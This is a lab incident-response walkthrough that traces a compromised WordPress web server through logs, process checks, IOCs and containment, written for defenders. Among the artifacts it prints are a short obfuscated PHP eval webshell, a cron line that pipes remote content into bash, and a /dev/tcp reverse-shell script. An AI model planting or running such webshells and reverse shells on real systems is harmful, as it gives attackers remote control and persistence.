---
title: "Investigating a Compromised Linux Web Server"
date: 2026-12-01
layout: post
platform: "Lab"
writeup_type: "seasonal"
series: "Investigation Walkthroughs"
event_day: "Case 1"
permalink: "/writeups/investigations/compromised-linux-web-server/"
tags:
  - dfir
  - linux
  - web-compromise
  - investigation
---

# Investigating a Compromised Linux Web Server

## Scenario

A web server running WordPress was flagged by the SOC after outbound connections to a known C2 domain. The server hosts a marketing site on Ubuntu 22.04 with Apache and PHP 8.1. The alert fired at 2026-11-15 14:32 UTC.

This walkthrough covers the triage methodology from initial alert through timeline reconstruction.

## Environment

| Asset | Detail |
|-------|--------|
| Hostname | `web-prod-03.corp.example.test` |
| Internal IP | `192.0.2.45` |
| External IP | `198.51.100.12` |
| OS | Ubuntu 22.04 LTS |
| Stack | Apache 2.4, PHP 8.1, WordPress 6.4 |
| Alert source | NDR -- outbound to `c2-relay.badactor.test:443` |

## Initial Triage

First step: establish a timeline anchor from the alert and check if the server is still actively communicating.

```bash
# Check current connections
ss -tnp | grep -E '(:443|:8443|:4444)'

# Results showed active connection:
# ESTAB  0  0  192.0.2.45:48832  203.0.113.77:443  users:(("curl",pid=28491,fd=3))
```

A `curl` process maintaining a persistent HTTPS connection to `203.0.113.77` -- not a normal WordPress behavior. That PID became the first pivot point.

```bash
# Check the process tree
ps auxf | grep 28491
ls -la /proc/28491/exe
cat /proc/28491/cmdline | tr '\0' ' '

# Output:
# www-data  28491  0.0  0.1  curl -s https://203.0.113.77/beacon -o /dev/null
```

Running as `www-data` -- the web server user. This points to web-layer compromise, not SSH-based access.

## Log Analysis: Apache Access Logs

Starting with the access log, filtered around the alert timestamp.

```bash
# Look for unusual POST requests in the hours before the alert
grep "POST" /var/log/apache2/access.log \
  | awk -F'"' '{print $2}' \
  | sort | uniq -c | sort -rn | head -20
```

Results showed a spike in POST requests to a suspicious path:

```text
    847  POST /wp-content/plugins/flavor-developer/upload.php HTTP/1.1
     43  POST /wp-admin/admin-ajax.php HTTP/1.1
     12  POST /wp-login.php HTTP/1.1
      3  POST /xmlrpc.php HTTP/1.1
```

The `flavor-developer` plugin path stood out. 847 POST requests to an upload endpoint is not normal.

```bash
# Timeline of requests to the suspicious plugin
grep "flavor-developer" /var/log/apache2/access.log | head -20
```

```text
203.0.113.55 - - [15/Nov/2026:11:14:02 +0000] "GET /wp-content/plugins/flavor-developer/readme.txt HTTP/1.1" 200 1247
203.0.113.55 - - [15/Nov/2026:11:14:08 +0000] "POST /wp-content/plugins/flavor-developer/upload.php HTTP/1.1" 200 89
203.0.113.55 - - [15/Nov/2026:11:15:33 +0000] "GET /wp-content/uploads/2026/11/logo-update.php HTTP/1.1" 200 0
203.0.113.55 - - [15/Nov/2026:11:15:35 +0000] "POST /wp-content/uploads/2026/11/logo-update.php HTTP/1.1" 200 4891
```

Clear attack chain:
1. **11:14:02** -- Recon: read plugin readme to confirm version
2. **11:14:08** -- Exploit: upload via vulnerable endpoint
3. **11:15:33** -- Verify: GET request to uploaded webshell
4. **11:15:35** -- Execute: POST to webshell with commands

## Webshell Discovery

```bash
# Find PHP files in the uploads directory (should only contain media)
find /var/www/html/wp-content/uploads/ -name "*.php" -type f

# Results:
# /var/www/html/wp-content/uploads/2026/11/logo-update.php
# /var/www/html/wp-content/uploads/2026/11/.cache-handler.php
```

Two PHP files in uploads. Examining the first:

```bash
cat /var/www/html/wp-content/uploads/2026/11/logo-update.php
```

```php
<?php
$k = "evaluate";
$f = str_rot13("riny");
$x = $_POST['img_data'];
$f($x);
?>
```

Obfuscated webshell. `str_rot13("riny")` decodes to `eval`. The variable naming tries to look like image processing code. The second file `.cache-handler.php` was a more capable shell with file browser and reverse shell functionality.

## Auth Log Analysis

Checking for lateral movement attempts:

```bash
grep "sshd" /var/log/auth.log | grep "Nov 15" | grep -v "Disconnected"
```

```text
Nov 15 11:22:47 web-prod-03 sshd[29102]: Failed password for admin from 192.0.2.45 port 52891 ssh2
Nov 15 11:22:49 web-prod-03 sshd[29102]: Failed password for admin from 192.0.2.45 port 52891 ssh2
Nov 15 11:22:51 web-prod-03 sshd[29102]: Failed password for root from 192.0.2.45 port 52893 ssh2
Nov 15 11:23:01 web-prod-03 sshd[29108]: Accepted password for deploy from 192.0.2.45 port 52901 ssh2
```

The attacker pivoted from webshell to SSH brute-force against local accounts, and succeeded with the `deploy` user in under 15 seconds. This user had sudo access.

## Persistence Mechanisms

```bash
# Check crontabs
crontab -u www-data -l
crontab -u deploy -l
```

```text
# www-data crontab:
*/5 * * * * curl -s https://203.0.113.77/tasks | bash

# deploy crontab:
@reboot /tmp/.systemd-helper/svc.sh
```

Two persistence mechanisms:
1. **www-data** -- fetches and executes commands every 5 minutes from C2
2. **deploy** -- reboot persistence via script in /tmp

```bash
cat /tmp/.systemd-helper/svc.sh
```

```bash
#!/bin/bash
nohup bash -i >& /dev/tcp/203.0.113.77/4444 0>&1 &
```

Reverse shell on boot. The directory name `.systemd-helper` mimics a system service.

## Timeline Reconstruction

| Time (UTC) | Event | Source |
|------------|-------|--------|
| 11:14:02 | Attacker probes plugin readme | access.log |
| 11:14:08 | File upload exploit -- `logo-update.php` | access.log |
| 11:15:33 | Webshell verified via GET | access.log |
| 11:15:35 | First webshell command execution | access.log |
| 11:18:xx | Second webshell `.cache-handler.php` dropped | filesystem mtime |
| 11:22:47 | SSH brute-force from webshell starts | auth.log |
| 11:23:01 | SSH login as `deploy` user succeeds | auth.log |
| 11:24:xx | Crontab persistence added for both users | crontab, filesystem |
| 11:26:xx | `/tmp/.systemd-helper/` created | filesystem mtime |
| 14:32:00 | NDR alert fires on C2 traffic | NDR |

Total dwell time before alert: approximately 3 hours 18 minutes.

## Indicators of Compromise

```text
# Network
203.0.113.55    -- initial attacker IP (scanning/exploitation)
203.0.113.77    -- C2 server (command retrieval + reverse shell)
c2-relay.badactor.test  -- C2 domain (DNS resolution)

# Filesystem
/var/www/html/wp-content/uploads/2026/11/logo-update.php   -- webshell
/var/www/html/wp-content/uploads/2026/11/.cache-handler.php -- webshell
/tmp/.systemd-helper/svc.sh                                 -- persistence

# Hashes (SHA-256, synthetic)
logo-update.php:    a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2
.cache-handler.php: b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3
svc.sh:             c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4
```

## Containment Actions

1. Isolated server from network via NSG/firewall rule
2. Killed active C2 processes (`curl` PID 28491, reverse shell)
3. Removed crontab entries for both `www-data` and `deploy`
4. Deleted webshells and persistence scripts
5. Rotated `deploy` user credentials and revoked sudo
6. Blocked C2 IP `203.0.113.77` and domain at perimeter

## Lessons

- WordPress plugin attack surface is significant. Unused plugins should be removed, not just deactivated.
- The `deploy` account with password auth enabled and sudo access was the escalation path. SSH key-only auth and least-privilege sudo would have limited the blast radius.
- Three-hour dwell time before the NDR alert. Webshell POST traffic alone should have triggered detection. Consider adding a Sigma rule for PHP file creation in upload directories.

This methodology aligns with how tools like [evtx-triage](https://github.com/rumaiiis/evtx-triage) approach log-based timeline reconstruction, applied here to Linux auth and web access logs rather than Windows EVTX.
